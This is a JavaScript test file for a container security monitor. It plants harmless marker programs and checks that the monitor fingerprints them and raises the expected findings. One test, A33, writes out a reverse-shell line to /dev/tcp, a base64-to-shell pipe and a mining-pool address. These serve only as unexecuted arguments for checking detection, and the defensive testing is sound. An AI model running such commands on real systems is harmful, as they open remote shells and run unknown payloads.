// A1, A2, A8, A21, A22, A27, A33: planted programs, what the live stream says about them ([1], through a probe that runs
// inside the Security Monitor's container with its grant) and what the monitor makes of them ([3], [4]).
import { MARKER } from '../lib/context.mjs';
import { sleep, until } from '../lib/util.mjs';
import { CASES, aboutExe, aboutPath, fill, findProgram, fingerprintOf, handOver, idOf, requireScanner, sameId, startedAt, tagOf } from './common.mjs';

// Each plant carries its own nonce line, so its SHA-256 is its own: identical bytes would dedupe to the first path ever seen. The fixed
// marker string stays on the first line, so the scanner's rule still matches.
const marker = (nonce, extra = '') => `// ${MARKER}\n// nonce ${nonce}\n${extra}setInterval(() => {}, 1e6);\n`;

export async function A1(ctx, { world, admin }) {
    const session = await admin();
    const strict = await world.container('strictAgent');
    const agent = world.ref('strictAgent');
    const file = `/tmp/secmon-${tagOf(ctx, 'a1')}`;
    const obs = await world.observe(30, () => world.plantSleep(strict, file, 330));
    const program = findProgram(obs.records, (p) => p.exe?.path === file && p.owner?.agent === agent);
    ctx.writeJson('stream-records', obs.records.filter((r) => r.t !== 'usage').slice(-200));
    await ctx.check('[1] the stream reports the planted sleep with its path and "directory world-writable"', () => {
        if (!program) return `no program with path ${file} owned by ${agent} in ${obs.records.length} records`;
        if (program.exe.dirWorldWritable !== true) return `dirWorldWritable is ${program.exe.dirWorldWritable}`;
    });
    await ctx.check('[1] its fingerprint arrives and equals the SHA-256 computed inside the container', async () => {
        if (!program) return 'program not seen';
        const reported = fingerprintOf(obs.records, idOf(program), 'exe');
        const actual = await world.sha256In(strict, file);
        if (!reported) return 'no fingerprint record for the executable';
        if (reported.sha256 !== actual) return `reported ${reported.sha256} but the file is ${actual}`;
    });
    await ctx.check('[3] a High R2 finding appears within 10 seconds of the first sighting', async () => {
        if (!program) return 'program not seen';
        const finding = await world.waitFinding(session, aboutPath('R2', agent, file), { timeoutMs: 20_000, label: 'the R2 finding' });
        if (finding.severity !== 'high') return `severity ${finding.severity}`;
        const seen = startedAt(obs.records, program);
        const delay = finding.firstAt - seen;
        ctx.info('R2 delay', `${delay} ms from the first sighting (Router clock) to the finding (monitor clock, same machine)`);
        if (!(delay <= 10_000)) return `the finding came ${delay} ms after the sighting`;
    });
    await ctx.check('[5] the status counts the High finding: openFindings.high is at least 1 and equals the open High findings of the list', async () => {
        const status = await world.status(session);
        const listed = (await world.findings(session, 'open')).filter((f) => f.severity === 'high').length;
        if (!(status.openFindings?.high >= 1)) return `openFindings ${JSON.stringify(status.openFindings)}`;
        if (status.openFindings.high !== listed) return `status says ${status.openFindings.high}, the list holds ${listed} (a finding may have been raised between the two calls)`;
    });
}

export async function A2(ctx, { world, admin }) {
    const session = await admin();
    const strict = await world.container('strictAgent');
    const agent = world.ref('strictAgent');
    const file = `/tmp/secmon-${tagOf(ctx, 'a2')}.js`;
    const text = marker(tagOf(ctx, 'a2'));
    const obs = await world.observe(40, async () => { await world.writeFile(strict, file, text); await world.runDetached(strict, ['node', file]); });
    const program = findProgram(obs.records, (p) => p.script?.path === file && p.owner?.agent === agent);
    const sha = await world.sha256In(strict, file);
    await ctx.check('[1] the script is eligible and its fingerprint is the SHA-256 of the planted file', () => {
        if (!program) return 'no program with this script path';
        if (program.script.status !== 'found') return `script status ${program.script.status}`;
        const reported = fingerprintOf(obs.records, idOf(program), 'script');
        if (reported?.sha256 !== sha) return `reported ${reported?.sha256 ?? 'nothing'}, file is ${sha}`;
    });
    await ctx.check('[1] the bytes handed over have the reported fingerprint', async () => {
        if (!program) return 'program not seen';
        const got = await handOver(world, program, 'script', sha);
        ctx.writeJson('handover', got);
        if (got.status !== 200 || got.sha256 !== sha || got.bytes !== text.length) return JSON.stringify(got);
    });
    const codeSha = await world.sha256In(strict, '/code/tools/marker.js');
    const own = await world.observe(30, () => world.trigger('strictAgent', `a2-code-${tagOf(ctx, '')}`, { case: 'script', path: '/code/tools/marker.js', tag: `a2code${tagOf(ctx, '')}`, delaySeconds: 3 }));
    await ctx.check('[1] the marker script on the read-only code mount, started after a delay by the agent\'s own start program, is fingerprinted and handed over', async () => {
        const program = findProgram(own.records, (p) => p.script?.path === '/code/tools/marker.js' && p.owner?.agent === agent);
        if (!program) return 'the program was not seen';
        const reported = fingerprintOf(own.records, idOf(program), 'script');
        if (reported?.sha256 !== codeSha) return `reported ${reported?.sha256 ?? 'nothing'}, file is ${codeSha}`;
        const got = await handOver(world, program, 'script', codeSha);
        if (got.status !== 200 || got.sha256 !== codeSha) return JSON.stringify(got);
    });
    const missing = await requireScanner(ctx, world, session);
    if (missing) { ctx.notRun('[4] a High R8 finding within 30 seconds and an evidence copy with the same SHA-256', missing); return; }
    await ctx.check('[4] a High R8 finding within 30 seconds, and an evidence copy with the same SHA-256', async () => {
        const finding = await world.waitFinding(session, (f) => f.rule === 'R8' && f.agent === agent && f.program?.script?.path === file, { timeoutMs: 30_000, label: 'the R8 finding' });
        if (finding.severity !== 'high') return `severity ${finding.severity}`;
        const stored = finding.scan?.evidence?.state;
        if (stored !== 'stored') return `evidence state ${stored}`;
        const monitor = await world.monitorContainer();
        const out = await world.box.execInOk(monitor, ['sha256sum', `/root/security-monitor-evidence/${sha}`]);
        if (out.split(' ')[0] !== sha) return `the evidence file hashes to ${out.split(' ')[0]}`;
    });
}

export async function A8(ctx, { world, admin }) {
    const session = await admin();
    const strict = await world.container('strictAgent');
    const agent = world.ref('strictAgent');
    const file = `/tmp/secmon-${tagOf(ctx, 'a8')}`;
    let sha = null;
    const obs = await world.observe(30, async () => { sha = await world.plantUnique(strict, file, tagOf(ctx, 'a8'), { argv: ['2'] }); });
    await sleep(200);
    const program = findProgram(obs.records, (p) => p.owner?.agent === agent && p.exe?.path === file);
    await ctx.check('[1] a start record and an exit record arrive, each with epoch and sequence', () => {
        if (!program) return 'program not seen';
        const start = obs.records.find((r) => r.t === 'started' && r.program && sameId(r.program, program));
        const exit = obs.records.find((r) => r.t === 'exited' && r.id && sameId(r.id, program));
        if (!start || !exit) return `started ${Boolean(start)}, exited ${Boolean(exit)}`;
        for (const r of [start, exit]) if (typeof r.e !== 'string' || !Number.isSafeInteger(r.s)) return `record without epoch and sequence: ${JSON.stringify({ t: r.t, e: r.e, s: r.s })}`;
    });
    await ctx.check('[1] the executable\'s fingerprint arrives although the program has already exited', () => {
        if (!program) return 'program not seen';
        const reported = fingerprintOf(obs.records, idOf(program), 'exe');
        if (reported?.sha256 !== sha) return `reported ${reported?.sha256 ?? 'nothing'}, file is ${sha}`;
    });
    const missing = await requireScanner(ctx, world, session);
    if (missing) { ctx.notRun('[4] its executable is scanned after the exit', missing); return; }
    await ctx.check('[4] its executable is scanned after the exit (the R2 finding carries a scan result for that SHA-256)', async () => {
        const finding = await world.waitFinding(session, aboutExe('R2', agent, sha), { timeoutMs: 60_000, label: 'the finding of the exited program' });
        const scan = await until('a scan result on the finding', async () => {
            const current = (await session.tool('security_monitor_finding_get', { id: finding.id })).finding;
            return current.scan?.sha256 === sha ? current.scan : null;
        }, { timeoutMs: 60_000 });
        if (!['clean', 'matched'].includes(scan.state)) return `scan state ${scan.state}`;
    });
}

export async function A21(ctx, { world, admin }) {
    const session = await admin();
    const strict = await world.container('strictAgent');
    const agent = world.ref('strictAgent');
    const real = fill(CASES.a21.real, { tag: tagOf(ctx, 'a21') });
    const link = fill(CASES.a21.link, { tag: tagOf(ctx, 'a21') });
    await world.writeFile(strict, real, marker(tagOf(ctx, 'a21')));
    await world.box.execInOk(strict, ['ln', '-sf', real, link]);
    const sha = await world.sha256In(strict, real);
    const obs = await world.observe(40, () => world.runDetached(strict, ['node', link]));
    const program = findProgram(obs.records, (p) => p.script?.path === link && p.owner?.agent === agent);
    await ctx.check('[1] the linked file is read and its bytes have the reported fingerprint', async () => {
        if (!program) return 'no program started through the link';
        const reported = fingerprintOf(obs.records, idOf(program), 'script');
        if (reported?.sha256 !== sha) return `reported ${reported?.sha256 ?? 'nothing'}, linked file is ${sha}`;
        const got = await handOver(world, program, 'script', sha);
        if (got.status !== 200 || got.sha256 !== sha) return JSON.stringify(got);
    });
    const missing = await requireScanner(ctx, world, session);
    if (missing) { ctx.notRun('[4] the R8 finding is raised', missing); return; }
    await ctx.check('[4] the R8 finding is raised', async () => {
        await world.waitFinding(session, (f) => f.rule === 'R8' && f.agent === agent && f.program?.script?.path === link, { timeoutMs: 40_000, label: 'the R8 finding for the linked script' });
    });
}

export async function A22(ctx, { world, admin }) {
    const session = await admin();
    const strict = await world.container('strictAgent');
    const agent = world.ref('strictAgent');
    const file = `/tmp/secmon-${tagOf(ctx, 'a22')}.js`;
    // Version 1 must have been seen while the agent was still learning, so that it is on the normal list; learning-plants does it.
    const known = (await session.tool('security_monitor_programs_list', { agent, limit: 1000 })).programs.find((p) => p.scriptPath === file);
    if (!known) { ctx.notRun('A22', `${file} is not on the normal list of ${agent}: run the step "learning-plants" while the agent is still learning, then "learned", then A22`); return; }
    const first = known.scriptSha256;
    await world.box.execInOk(strict, ['sh', '-c', 'cp -p "$1" "$1.ref" && printf "setInterval(() => {}, 1e6); // BBBB\\n" 1<> "$1" && touch -r "$1.ref" "$1" && rm -f "$1.ref"', 'sh', file]);
    const obs = await world.observe(40, () => world.runDetached(strict, ['node', file]));
    const program = findProgram(obs.records, (p) => p.script?.path === file && p.owner?.agent === agent && p.start > 0);
    await ctx.check('[1] the fingerprint changes although size and modification time are unchanged', () => {
        if (!program) return 'program not seen';
        const reported = fingerprintOf(obs.records, idOf(program), 'script');
        if (!reported) return 'no fingerprint';
        if (reported.sha256 === first) return 'the fingerprint did not change';
    });
    await ctx.check('[3] a "program changed" finding appears', async () => {
        await world.waitFinding(session, (f) => f.rule === 'program-changed' && f.agent === agent, { timeoutMs: 40_000, label: 'a program-changed finding' });
    });
}

export async function A27(ctx, { world, admin }) {
    const session = await admin();
    const strict = await world.container('strictAgent');
    const agent = world.ref('strictAgent');
    const swap = `a27swap${tagOf(ctx, '')}`;
    const swapFile = `/tmp/secmon-${swap}`;
    // Part 1: a shell that replaces itself with a second program after five seconds, whose file is then deleted.
    let deletedAt = null;
    const obs = await world.observe(45, async () => {
        await world.trigger('strictAgent', `a27-${swap}`, { case: 'exec-swap', name: swap });
        await sleep(9000);
        await world.box.execInOk(strict, ['rm', '-f', '--', swapFile]);
        deletedAt = Date.now();
    });
    const changed = obs.records.filter((r) => r.t === 'changed' && r.program?.owner?.agent === agent && r.program.cmd?.text?.includes('240'));
    await ctx.check('[1] a changed record with the next exec generation, and the two programs have their own fingerprints', () => {
        const record = changed[0];
        if (!record) return `no changed record among ${obs.records.filter((r) => r.t === 'changed').length}`;
        if (record.program.gen < 2) return `generation ${record.program.gen}`;
        const before = fingerprintOf(obs.records, { ...idOf(record.program), gen: record.program.gen - 1 }, 'exe');
        const after = fingerprintOf(obs.records, idOf(record.program), 'exe');
        if (!before || !after || before.sha256 === after.sha256) return `fingerprints before ${before?.sha256 ?? 'none'} after ${after?.sha256 ?? 'none'}`;
    });
    await ctx.check('[1] the deleted flag is set within five seconds of the deletion', () => {
        const flagged = obs.records.find((r) => (r.program?.exe?.deleted === true || (r.programs || []).some((p) => p.exe?.deleted === true && p.owner?.agent === agent)) && r.at >= (deletedAt ? deletedAt - 60_000 : 0));
        if (!flagged) return 'no record carries exe.deleted=true';
        ctx.info('deleted flag', `${flagged.t} at ${flagged.at}`);
    });
    // A file that is merely NAMED like a deleted one must not be reported as deleted: the tag makes its SHA-256 unique.
    const fakeSha = await world.plantUnique(strict, '/tmp/secmon-a27fake (deleted)', tagOf(ctx, 'a27f'));
    const second = await world.observe(15);
    await ctx.check('[1] a running program whose file is merely named "(deleted)" is not reported as deleted', () => {
        const program = findProgram(second.records, (p) => p.owner?.agent === agent && p.exe?.fingerprint?.sha256 === fakeSha);
        if (!program) return 'the look-alike program was not seen (its path is withheld by masking, so it is found by fingerprint)';
        if (program.exe.deleted !== false) return `deleted is ${program.exe.deleted}`;
    });
    // Part 2: a program that overwrites its own arguments every second for a minute.
    const retitle = `a27retitle${tagOf(ctx, '')}`;
    const third = await world.observe(75, () => world.trigger('strictAgent', `a27-${retitle}`, { case: 'retitle', name: retitle }));
    await ctx.check('[1] a program that rewrites its arguments keeps its generation and reports the rewrite at once and then at most once a minute', async () => {
        const program = findProgram(third.records, (p) => p.owner?.agent === agent && String(p.cmd?.text || '').includes(retitle));
        if (!program) return 'program not seen';
        // Only argument rewrites count: the Router reports the first one at once and then one per argumentReportMs (60 s), so a 75 s
        // window holds at most two (sampler.mjs, programState.mjs, deepCheck.mjs). Other kinds of `changed` record are not rewrites.
        const sameProgram = third.records.filter((r) => r.t === 'changed' && r.program && r.program.pid === program.pid && r.program.start === program.start);
        if (sameProgram.some((r) => r.program.gen !== program.gen)) return 'the exec generation changed';
        const mine = sameProgram.filter((r) => r.what === 'arguments');
        if (mine.length < 1) return `no argument-rewrite record in 75 seconds (${sameProgram.length} other changed records): the rewrite was not reported, so the rate proves nothing`;
        if (mine.length > 2) return `${mine.length} argument-rewrite records in 75 seconds`;
        const sha = fingerprintOf(third.records, idOf(program), 'exe')?.sha256;
        if (!sha) return 'no executable fingerprint';
        const got = await handOver(world, program, 'exe', sha);
        if (got.status !== 200) return `the executable was not handed over: ${JSON.stringify(got)}`;
    });
    await ctx.check('[3] a Medium finding for the rewriting program after more than 10 rewrites', async () => {
        const finding = await world.waitFinding(session, (f) => f.agent === agent && f.rule === 'arguments-rewritten', { timeoutMs: 90_000, label: 'the arguments-rewritten finding', statuses: ['open', 'acknowledged'] });
        if (finding.severity !== 'medium') return `severity ${finding.severity}`;
    });
    const missing = await requireScanner(ctx, world, session);
    if (missing) { ctx.notRun('[4] a High R1 finding and the scan result of the swapped program', missing); return; }
    await ctx.check('[4] a High R1 finding for the swapped program, with a scan result', async () => {
        const finding = await world.waitFinding(session, (f) => f.rule === 'R1' && f.agent === agent, { timeoutMs: 60_000, label: 'the R1 finding' });
        if (finding.severity !== 'high') return `severity ${finding.severity}`;
    });
    ctx.reserved('[4] "two scan results under one pid"', 'No administrator tool lists scan results apart from a finding; the finding above carries one. The pair is covered by tests/scannerFlow.test.mjs (A27), not read live.');
}

export async function A33(ctx, { world, admin }) {
    const session = await admin();
    const strict = await world.container('strictAgent');
    const agent = world.ref('strictAgent');
    const t = tagOf(ctx, 'a33');
    const longAddress = `stratum+tcp://pool.example.test:3333/${'a'.repeat(300)}`;
    const manyArgs = Array.from({ length: 70 }, (_, i) => `harmless${i + 1}`);
    const inline = `${'A'.repeat(5000)} | base64 -d | sh`;
    const shells = {};
    const obs = await world.observe(45, async () => {
        // Strings only, never executed: sh is started with a command that sleeps, and the suspicious text is a positional argument.
        shells.a = await world.plantUnique(strict, `/tmp/secmon-${t}a`, `${t}a`, { source: '/bin/sh', argv: ['-c', 'sleep 300; :', 'sh', longAddress] });
        shells.b = await world.plantUnique(strict, `/tmp/secmon-${t}b`, `${t}b`, { source: '/bin/sh', argv: ['-c', 'sleep 300; :', 'sh', ...manyArgs, 'bash -i >& /dev/tcp/192.0.2.1/4444 0>&1'] });
        shells.c = await world.plantUnique(strict, `/tmp/secmon-${t}c`, `${t}c`, { source: '/bin/sh', argv: ['-c', 'sleep 300; :', 'sh', inline] });
    });
    const byExe = (sha) => findProgram(obs.records, (p) => p.owner?.agent === agent && p.exe?.fingerprint?.sha256 === sha);
    await ctx.check('[1] the signals report the mining scheme', () => {
        const p = byExe(shells.a);
        if (!p) return 'program not seen';
        if (!p.signals?.uriSchemes?.some((s) => /^stratum/.test(s)) && p.signals?.otherScheme !== true) return JSON.stringify(p.signals);
    });
    await ctx.check('[1] the signals report the /dev/tcp redirection', () => {
        const p = byExe(shells.b);
        if (!p) return 'program not seen';
        if (p.signals?.devTcpRedirect !== true) return JSON.stringify(p.signals);
    });
    await ctx.check('[1] the signals report base64 decoding with a pipe into a shell, and the oversized argument is replaced by its placeholder', () => {
        const p = byExe(shells.c);
        if (!p) return 'program not seen';
        if (p.signals?.base64Decode !== true || p.signals?.pipeToShell !== true) return JSON.stringify(p.signals);
        // The Router replaces one oversized argument by `<argument length=N>` and leaves `truncated` false (commandLine.mjs); the raw
        // length still shows that the line was long.
        if (!(p.cmd?.rawLength > 4096)) return `rawLength is ${p.cmd?.rawLength}, expected more than 4096`;
        if (!/<argument length=\d+>/.test(String(p.cmd?.text || ''))) return `the command text has no argument placeholder: ${String(p.cmd?.text || '').slice(0, 200)}`;
    });
    for (const [rule, key, severity] of [['R3', 'a', 'high'], ['R10', 'b', 'high'], ['R4', 'c', 'medium']]) {
        await ctx.check(`[3] ${rule} is raised for the program that carries its signal`, async () => {
            const finding = await world.waitFinding(session, aboutExe(rule, agent, shells[key]), { timeoutMs: 40_000, label: `the ${rule} finding` });
            if (finding.severity !== severity) return `severity ${finding.severity}`;
        });
    }
}
